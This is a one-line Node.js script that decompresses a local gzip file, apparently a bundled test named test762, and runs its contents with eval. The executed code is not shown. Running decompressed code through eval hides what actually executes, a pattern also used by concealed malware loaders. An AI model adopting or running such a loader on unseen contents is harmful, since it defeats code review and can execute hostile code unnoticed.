const fs=require('fs'),zlib=require('zlib');const b=zlib.gunzipSync(fs.readFileSync('test762-full.cjs.gz')).toString();eval(b);
